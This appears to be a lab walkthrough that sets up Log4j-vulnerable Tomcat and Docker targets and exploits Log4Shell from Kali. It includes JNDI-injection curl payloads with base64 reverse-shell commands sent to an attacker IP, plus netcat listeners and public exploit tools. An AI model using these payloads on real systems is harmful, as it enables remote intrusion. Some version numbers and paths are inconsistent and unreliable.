## Exploiting Log4j Vulnerable Application
### Configuring the Vulnerable Application
For this I used a vulnerable web application for a tomcat server in a docker container.

Clone the github repository to the linux workstation in the root home folder:
```
git clone https://github.com/kozmer/log4j-shell-poc
cd log4j-shell-poc
```

Remove the file `poc.py`. This is the exploit we will use on the Kali box and is not necessary here
```
rm poc.py
rm requirements.txt
```

Set up docker
```
sudo apt install docker.io
```

Build the docker file
```
sudo docker build -t log4j-shell-poc
```

Run the file
```
sudo docker run --network host log4j-shell-poc
```

### Exploiting the Vulnerable Application
Clone the github repository to the Kali Box in the user home folder:
```
git clone https://github.com/kozmer/log4j-shell-poc
cd log4j-shell-poc
```

You will need to download the Java SE Development kit 8u20 from: https://www.oracle.com/java/technologies/javase/javase8-archive-downloads.html#license-lightbox. An oracle account is needed but it's free.

Place the downloaded file into the log4j-shell-poc directory and unpack it
```
sudo tar -xf jdk-8u20-linux-x64.tar.gz
```

Install pip and python3. We will need this to run the exploit
```
sudo apt install python3
sudo apt install pip
```

Install the requirements
```
pip install -r requirements.txt
```

All we need from this directory at this point is the poc.py and jdk file, so feel free to clean up a little.

Before we run the exploit, lets update the verbiage to be more clear!
I found [this modified version](https://github.com/kozmer/log4j-shell-poc/blob/99e7790c3ef7c8f106d7fb9a5a798688a942b36b/poc.py) of the poc.py file which has extra options for more versatility.

Start the exploit:
```
sudo python3 poc.py --serversip 192.168.101 --webport 8000 --ncip 192.168.1.101 --ncport 9001
```
* Note: "serversip" here referes to a python server that the exploit sets up on the Kali Box. This is not the IP of the tomcat server.

Start a netcat session from a new terminal 
```
nc -nvlp 9001
```

Open the webserver in a the browser
```
http://192.168.1.100:8080/
```

You may have noticed that after running the poc.py file, starting the python server, an injection command was printed. This is what we will use to exploit the box!
![The_Payload](https://user-images.githubusercontent.com/59936853/155239908-ab6a5a5e-e7ba-4291-b3f3-02c747473bc9.PNG)

Copy this command and put in the username box on the webapp:

![Username](https://user-images.githubusercontent.com/59936853/155239979-393a8b2f-d5db-458c-bed9-63a541fa3ef1.PNG)

Then hit the login button and watch the magic unfold:

![Explit_Working](https://user-images.githubusercontent.com/59936853/155240021-ef3db612-b00d-4540-97f6-748519a1e5b9.PNG)

In the netcat session you will have root privileges and the power to commit some tomfoolery.

### Scanning for the Vulnerability



## Configuration with Vulnerable Tomcat Server
### Installing Java
Begin by installing the default Java applications. 

We will need these so that we can implement the vulnerable Log4j version later.

```
sudo apt update
sudo apt install default-jdk
java -version
```
This should be an older version, however, it may not matter.

### Installing the Tomcat server
A user is needed to run the tomcat service. For that, run the following command:
`sudo useradd -m -U -d /opt/tomcat -s /bin/false tomcat`

Now we can begin installing Tomcat:
```
cd /tmp
wget https://archive.apache.org/dist/tomcat/tomcat-8/v8.5.3/bin/apache-tomcat-8.5.3.tar.gz
```

Alternatively, you can curl the website:
```
curl -O https://archive.apache.org/dist/tomcat/tomcat-8/v8.5.3/bin/apache-tomcat-8.5.3.tar.gz
```

Extract the download to the `/opt/tomcat/` directory
```
sudo mkdir /opt/tomcat
tar -xf apache-tomcat-8.5.3.tar.gz
sudo mv apache-tomcat-8.5.3 /opt/tomcat/
```

Give the Tomcat user and group the proper permissions and set the shell scripts:
```
sudo chown -R tomcat: /opt/tomcat
sudo sh -c 'chmod +x /opt/tomcat/apache-tomcat-8.5.3/bin/*.sh'
```

Now we need to set up the unit file so that Tomcat runs as a service:
```
sudo nano /etc/systemd/system/tomcat.service
```

And paste this configuration:
```
[Unit]
Description=Tomcat 8.0 servlet container
After=network.target
[Service]
Type=forking
User=tomcat
Group=tomcat
Environment="JAVA_HOME=/usr/lib/jvm/default-java"
Environment="JAVA_OPTS=-Djava.security.egd=file:///dev/urandom"
Environment="CATALINA_BASE=/opt/tomcat/apache-tomcat-8.5.3"
Environment="CATALINA_HOME=/opt/tomcat/apache-tomcat-8.5.3"
Environment="CATALINA_PID=/opt/tomcat/apache-tomcat-8.5.3/temp/tomcat.pid"
Environment="CATALINA_OPTS=-Xms512M -Xmx1024M -server -XX:+UseParallelGC"
ExecStart=/opt/tomcat/apache-tomcat-8.5.3/bin/startup.sh
ExecStop=/opt/tomcat/apache-tomcat-8.5.3/bin/shutdown.sh
[Install]
WantedBy=multi-user.target
```

### Turning on the Server:
```
sudo systemctl daemon-reload
sudo systemctl start tomcat
sudo systemctl status tomcat
```

Assuming the Tomcat server is up and running, we can now add the management interface!
```
sudo nano /opt/tomcat/apache-tomcat-8.5.3/conf/tomcat-users.xml
```

Add this code at the bottom of the file:
```
 <role rolename="admin-gui"/>
 <role rolename="manager-gui"/>
 <user username="admin" password="admin_password" roles="admin-gui,manager-gui"/>
</tomcat-users>
```

This should give the new user access to the web interface after a restart at `http://ip-address:8080/manager/html.`

### Installing Vulnerable Log4j!

Start by navigating to the CATALINA_BASE libraries directory!
```
sudo -i
cd /opt/tomcat/apache-tomcat-8.5.3/lib
```

Now create the `log4j.properties` file with the following contents:
```
log4j.rootLogger = INFO, CATALINA

# Define all the appenders
log4j.appender.CATALINA = org.apache.log4j.DailyRollingFileAppender
log4j.appender.CATALINA.File = ${catalina.base}/logs/catalina
log4j.appender.CATALINA.Append = true
log4j.appender.CATALINA.Encoding = UTF-8
# Roll-over the log once per day
log4j.appender.CATALINA.DatePattern = '.'yyyy-MM-dd'.log'
log4j.appender.CATALINA.layout = org.apache.log4j.PatternLayout
log4j.appender.CATALINA.layout.ConversionPattern = %d [%t] %-5p %c- %m%n

log4j.appender.LOCALHOST = org.apache.log4j.DailyRollingFileAppender
log4j.appender.LOCALHOST.File = ${catalina.base}/logs/localhost
log4j.appender.LOCALHOST.Append = true
log4j.appender.LOCALHOST.Encoding = UTF-8
log4j.appender.LOCALHOST.DatePattern = '.'yyyy-MM-dd'.log'
log4j.appender.LOCALHOST.layout = org.apache.log4j.PatternLayout
log4j.appender.LOCALHOST.layout.ConversionPattern = %d [%t] %-5p %c- %m%n

log4j.appender.MANAGER = org.apache.log4j.DailyRollingFileAppender
log4j.appender.MANAGER.File = ${catalina.base}/logs/manager
log4j.appender.MANAGER.Append = true
log4j.appender.MANAGER.Encoding = UTF-8
log4j.appender.MANAGER.DatePattern = '.'yyyy-MM-dd'.log'
log4j.appender.MANAGER.layout = org.apache.log4j.PatternLayout
log4j.appender.MANAGER.layout.ConversionPattern = %d [%t] %-5p %c- %m%n

log4j.appender.HOST-MANAGER = org.apache.log4j.DailyRollingFileAppender
log4j.appender.HOST-MANAGER.File = ${catalina.base}/logs/host-manager
log4j.appender.HOST-MANAGER.Append = true
log4j.appender.HOST-MANAGER.Encoding = UTF-8
log4j.appender.HOST-MANAGER.DatePattern = '.'yyyy-MM-dd'.log'
log4j.appender.HOST-MANAGER.layout = org.apache.log4j.PatternLayout
log4j.appender.HOST-MANAGER.layout.ConversionPattern = %d [%t] %-5p %c- %m%n

log4j.appender.CONSOLE = org.apache.log4j.ConsoleAppender
log4j.appender.CONSOLE.Encoding = UTF-8
log4j.appender.CONSOLE.layout = org.apache.log4j.PatternLayout
log4j.appender.CONSOLE.layout.ConversionPattern = %d [%t] %-5p %c- %m%n

# Configure which loggers log to which appenders
log4j.logger.org.apache.catalina.core.ContainerBase.[Catalina].[localhost] = INFO, LOCALHOST
log4j.logger.org.apache.catalina.core.ContainerBase.[Catalina].[localhost].[/manager] =\
  INFO, MANAGER
log4j.logger.org.apache.catalina.core.ContainerBase.[Catalina].[localhost].[/host-manager] =\
  INFO, HOST-MANAGER
```

**Download log4j** 
```
cd /home
sudo wget https://archive.apache.org/dist/logging/log4j/2.11.1/apache-log4j-2.11.1-bin.tar.gz
gunzip apache-log4j-2.11.1-bin.tar.gz
tar -xvf apache-log4j-2.11.1-bin.tar
```

Configuring Tomcat to use log4j
```
cp /home/apache-log4j-2.11.1-bin/log4j-api-2.11.1.jar /opt/tomcat/apache-tomcat-8.0.53/lib
cp /home/apache-log4j-2.11.2-bin/log4j-core-2.11.1.jar /opt/tomcat/apache-tomcat-8.0.53/lib
cp /home/apache-log4j-2.11.2-bin/log4j-appserver-2.17 /opt/tomcat/apache-tomcat-8.0.53/lib
cd /opt/tomcat/apache-tomcat-8.0.53/bin
rm tomcat-juli.jar
wget https://archive.apache.org/dist/tomcat/tomcat-8/v8.0.53/bin/extras/tomcat-juli.jar
cd /opt/tomcat/apache-tomcat-8.0.53/lib
wget https://archive.apache.org/dist/tomcat/tomcat-8/v8.0.53/bin/extras/tomcat-juli-adapters.jar
mv /opt/tomcat/apache-tomcat-8.0.53/conf/logging.properties  /opt/tomcat/apache-tomcat-8.0.53/conf/logging.properties.bak
systemctl restart tomcat
```



## Exploitation
### Exploitation Steps

On your Kali machine, download the exploit file, unzip it, and run it
```
wget https://github.com/black9/Log4shell_JNDIExploit/raw/main/JNDIExploit.v1.2.zip
unzip JNDIExploit.v1.2.zip
java -jar JNDIExploit-1.2-SNAPSHOT.jar -i your-private-ip -p 8888
```

Your Bad LDAP server should now be running on your Kali machine like below

![](https://github.com/richnadeau/Secure-Web-Application-CTF-Nadeau-Notter/blob/main/Screenshots/Log4J/Bad-LDAP.JPG?raw=true)

You can now trigger the exploit by running this following command on Kali (the -H command puts in a custom header of your choosing):

`curl target-ip-address:8080 -H 'X-Api-Version: ${jndi:ldap://attacker-ip:1389/Basic/Command/Base64/bWtub2QgL3RtcC9iYWNrcGlwZSBw}'`

`curl target-ip-address:8080 -H 'X-Api-Version: ${jndi:ldap://attacker-ip:1389/Basic/Command/Base64/L2Jpbi9zaCAwPC90bXAvYmFja3BpcGUgfCBuYyAxOTIuMTY4LjEuMTAxIDQ0NDQgMT4vdG1wL2JhY2twaXBl}'`

You can put in any command you want after the "Base64" part of the URL. You just need to make sure it is encoded in Base64. Below is a good source for encoding malicious commands that you want to run on the target box.

https://www.base64encode.org/

**NOTE:** In the example shown above, I curled both `mknod /tmp/backpipe p` and `/bin/sh 0</tmp/backpipe | nc 192.168.1.101 4444 1>/tmp/backpipe` encoded in base64 to the target box (192.168.1.100) so that it would open a reverse shell on my Kali box (192.168.1.101). I opened up a listener on my Kali machine using `nc -nlvp 4444` before running the exploit so that I would connect to the target machine using netcat. There are many different ways you can gain access to the box as you can send any remote commands over to the target box that you want as long as they are encoded via Base64, this is just the way we did it!

Below is a screenshot of a successful exploitation of Log4J.

![](https://github.com/richnadeau/Secure-Web-Application-CTF-Nadeau-Notter/blob/main/Screenshots/Log4J/Working-Exploit.JPG?raw=true)

## Configuration with Example Vulnerable Webserver
### Install Docker
```
sudo apt install docker
sudo apt install docker-compose
```

### Install git
```
sudo apt install git
```

### Clone the repo for the log4j website sample
```
git clone https://github.com/christophetd/log4shell-vulnerable-app
```

### Setup the log4j website
```
cd log4shell-vulnerable-app
sudo docker run --name vulnerable-app --rm -p 8080:8080 ghcr.io/christophetd/log4shell-vulnerable-app
```

This is what it will look like after docker run is finished setting up the log4J vulnerable app on your server.

![](https://github.com/richnadeau/Secure-Web-Application-CTF-Nadeau-Notter/blob/main/Screenshots/Log4J/Spring.JPG?raw=true)

You should now be able to connect to this webpage from your kali box with this address `http://address_of_machine:8080/`

This will print an error message. That is because there is currently nothing running through it.

**NOTE:** This Below part before the exploitation steps is another way to set up the vulnerable box.

Build the docker file so that your target server can be vulnerable to Log4J:

```
docker build . -t vulnerable-app
docker run -p 8080:8080 --name vulnerable-app --rm vulnerable-app
```

## Worked Cited
https://github.com/christophetd/log4shell-vulnerable-app

https://shadowslayerqwerty.medium.com/creating-a-netcat-reverse-shell-without-e-89b45134de99 (Reverse Shell working with NC being weird)

https://www.makeuseof.com/a-step-by-step-guide-to-installing-apache-tomcat-linux/ 